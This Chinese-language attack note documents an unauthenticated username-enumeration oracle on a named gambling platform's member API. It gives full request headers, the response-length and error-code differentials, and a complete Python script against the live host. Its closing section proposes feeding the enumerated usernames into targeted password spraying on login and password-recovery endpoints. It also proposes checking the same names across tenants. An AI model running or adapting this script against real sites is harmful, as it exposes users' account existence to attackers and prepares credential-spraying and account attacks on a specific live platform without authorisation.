# 2g93 系 /clientapi/LIVE-MEMBER/noauth/security/question 会员登录名存在性 oracle

## 一句话
零认证的「密保问题校验」接口对「登录名存在」与「登录名不存在」返回两套稳定可分的响应（长度 + 业务 code 双差分），可跨租户枚举会员登录名；仅泄露 1 bit，不构成账号接管。

## 适用指纹 / 前置条件
- 多租户博彩平台 H5 会员 API，路径前缀 `/clientapi/LIVE-MEMBER/`，SvelteKit 前端 + 内部 `live-app-gateway-h5` 网关。
- 租户路由键 = 请求头 `x-tenant-code`，**客户端完全可控**，无任何服务端绑定校验。
- 零账号 / 零 token / 零 Cookie / 零短信即可调用；不需要 `x-auth-token`。
- 请求体必须走**明文 JSON**：该 noauth 段对 SM2 密文体统一回 HTTP 400 / `code=103`。
- 需要一个**已知存在的登录名**作阳性对照（同站 `noauth/register` 免验证码可自注册取得，见 kb#657）。
- 必须直连目标：`requests` 用 `SESS.trust_env=False` 并清空 `http_proxy/https_proxy/ALL_PROXY`，或 `curl --noproxy '*'`。经平台代理访问该站常出 EOF/000 假阴性。

## 端点与请求

```
POST /clientapi/LIVE-MEMBER/noauth/security/question HTTP/1.1
Host: <target>
content-type: application/json;charset=UTF-8
x-tenant-code: <任意租户码，如 9BYL / LJTY>
x-timestamp: <毫秒时间戳>
x-device-id: H5|<32 hex>
x-app-version: 2.5.1
x-channel: H5
app-info: {"os":"Android","channel":"ZH9B","clientVersion":"1.0.0"}
user-agent: <普通移动端 Chrome UA>

{"memberName":"<登录名>","securityQuestionType":1,"securityQuestionValue":"张三"}
```

### 正控（登录名存在，答案故意错）
```
HTTP/1.1 200 OK
response-encrypt: false
len = 119

{"success":false,"code":"21054","msg":"密保问题校验失败","retry":false,"history":false,"data":null,"args":null}
```

### 阴性（登录名不存在）
```
HTTP/1.1 200 OK
response-encrypt: false
len = 124

{"success":false,"code":"500","msg":"网络异常，请稍后再试.","retry":false,"history":false,"data":null,"args":null}
```

## 判据

| 登录名 | HTTP | 响应体长度 | code | msg |
|---|---|---|---|---|
| 存在 | 200 | 119 | 21054 | 密保问题校验失败 |
| 不存在 | 200 | 124 | 500 | 网络异常，请稍后再试. |

- 长度与 code **同时**二分，互证；看字节数即可，不必解析中文。
- 分叉只由「登录名是否存在」决定：
  - `securityQuestionType` 换 1 手机 / 2 邮箱 / 3 证件、答案换错值 / 空串 `""` / 字面量 `"null"`，存在档一律 119B/21054 逐字节同形 ⇒ **答案内容不参与判据**；
  - 换 `x-tenant-code`（9BYL / LJTY / 2GAMXPJ）与对应租户的自有登录名，判据不变 ⇒ **跨租户通用**；
  - 请求方不带任何身份，判据不变 ⇒ 与调用者身份无关。

## 边界（实测阴性，别过度宣称）
1. 只泄露「登录名是否存在」一个比特；**不返回**密保问题文本、答案、是否设置过密保，**不返回** `securityToken`。
2. 对 `memberAccno`（邀请码短号）、`memberId`（长数字）、空串、他人 `memberId` 一律回 200/124B/500 —— **oracle 只对登录名生效**，不能用短号/id 反查。
3. 与 `passwordAndLogin` 无横向价值：该接口对空 token / 伪造 32hex token / 省略 `securityToken` 键三档一律 21054，改密闸门不可绕。
4. 不触及入金/订单/账变链路，定级 low。

## 常见失败原因
| 现象 | 原因 |
|---|---|
| 302 / len=0 | 头族不全（尤其缺 `app-info` / `x-tenant-code` / `x-device-id`） |
| 400 / `code=103` | body 被服务端当作 SM2 密文，需明文 JSON |
| 两档都 200/124B/500 | 传的是 memberAccno / memberId / 空串，不是登录名 |
| EOF / 000 / TLS 异常 | 走了代理；改 `--noproxy '*'` 或 `trust_env=False` |

## 复现脚本

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""2g93 系 /clientapi/LIVE-MEMBER/noauth/security/question 登录名存在性 oracle

用法:
  python3 secq_existence_oracle.py --host https://2g93.cc --tenant 9BYL \
      --existing <已知存在登录名> [--candidate <待判定登录名>] [--cross-tenant LJTY]

判据:
  存在   -> HTTP 200, len=119, code=21054, msg=密保问题校验失败
  不存在 -> HTTP 200, len=124, code=500,   msg=网络异常，请稍后再试.
"""
import argparse
import json
import os
import random
import sys
import time

import requests
import urllib3

urllib3.disable_warnings()

UA = ("Mozilla/5.0 (Linux; Android 12; SM-G991B) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36")
PATH = "/clientapi/LIVE-MEMBER/noauth/security/question"


def hexs(n: int) -> str:
    return "".join(random.choice("0123456789abcdef") for _ in range(n))


def make_session() -> requests.Session:
    for k in ("http_proxy", "https_proxy", "HTTP_PROXY", "HTTPS_PROXY",
              "ALL_PROXY", "all_proxy"):
        os.environ.pop(k, None)
    s = requests.Session()
    s.trust_env = False
    s.verify = False
    return s


def headers(tenant: str, device_id: str) -> dict:
    return {
        "content-type": "application/json;charset=UTF-8",
        "x-tenant-code": tenant,
        "x-timestamp": str(int(time.time() * 1000)),
        "x-device-id": device_id,
        "x-app-version": "2.5.1",
        "x-channel": "H5",
        "app-info": json.dumps({"os": "Android", "channel": "ZH9B",
                                "clientVersion": "1.0.0"},
                               separators=(",", ":")),
        "user-agent": UA,
    }


def probe(s, host, tenant, member, device_id, qtype=1, answer="张三"):
    body = {"memberName": member, "securityQuestionType": qtype,
            "securityQuestionValue": answer}
    r = s.post(host.rstrip("/") + PATH,
               headers=headers(tenant, device_id),
               data=json.dumps(body, ensure_ascii=False).encode("utf-8"),
               timeout=20)
    try:
        j = r.json()
    except Exception:
        j = {}
    return {
        "http": r.status_code,
        "len": len(r.content),
        "code": str(j.get("code")),
        "msg": j.get("msg"),
        "enc": r.headers.get("response-encrypt"),
    }


def classify(rec) -> str:
    if rec["code"] == "21054":
        return "EXISTS"
    if rec["code"] == "500" and rec["len"] == 124:
        return "NOT_EXISTS"
    return "UNKNOWN"


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="https://2g93.cc")
    ap.add_argument("--tenant", default="9BYL")
    ap.add_argument("--existing", required=True, help="已知存在的会员登录名")
    ap.add_argument("--candidate", default=None, help="待判定的登录名")
    ap.add_argument("--cross-tenant", default=None, help="可选：换租户复验")
    ap.add_argument("--delay", type=float, default=6.5, help="请求间隔秒")
    a = ap.parse_args()

    s = make_session()
    dev = "H5|" + hexs(32)

    # 0) 可达性对照
    try:
        r = s.get(a.host.rstrip("/") + "/api/pub/env", timeout=15)
        print("[0] baseline /api/pub/env -> %s %dB" % (r.status_code, len(r.content)))
        if r.status_code != 200:
            print("    [!] 目标不可达或路径不符，先修通道再谈判据")
    except Exception as e:
        print("[0] baseline failed: %r -> 先排查网络/代理" % (e,))
        sys.exit(2)

    # 1) 阳性对照
    pos = probe(s, a.host, a.tenant, a.existing, dev)
    time.sleep(a.delay)

    # 2) 阴性对照
    neg_name = "wx" + hexs(12)
    neg = probe(s, a.host, a.tenant, neg_name, dev)
    time.sleep(a.delay)

    print("[1] existing  %r -> %s" % (a.existing, pos))
    print("[2] nonexist  %r -> %s" % (neg_name, neg))

    ok = classify(pos) == "EXISTS" and classify(neg) == "NOT_EXISTS"
    print("[*] oracle =", "HOLDS" if ok else "NOT PROVEN")

    # 3) 待判定
    if a.candidate:
        time.sleep(a.delay)
        cand = probe(s, a.host, a.tenant, a.candidate, dev)
        print("[3] candidate %r -> %s => %s"
              % (a.candidate, cand, classify(cand)))

    # 4) 跨租户复验
    if a.cross_tenant:
        time.sleep(a.delay)
        cross = probe(s, a.host, a.cross_tenant, a.existing, dev)
        print("[4] cross-tenant %s -> %s => %s"
              % (a.cross_tenant, cross, classify(cross)))


if __name__ == "__main__":
    main()
```

## 失陷后价值
- 拿到一批「确定存在」的会员登录名后，可喂给同站登录/找回密码/活动等接口做定向喷洒（需自行评估限速与锁定策略）。
- 跨租户枚举可对比同一登录名在多个 `x-tenant-code` 下的存在性，判断站群账号是否复用。
- 不用于账号接管：本接口不返回任何凭据材料。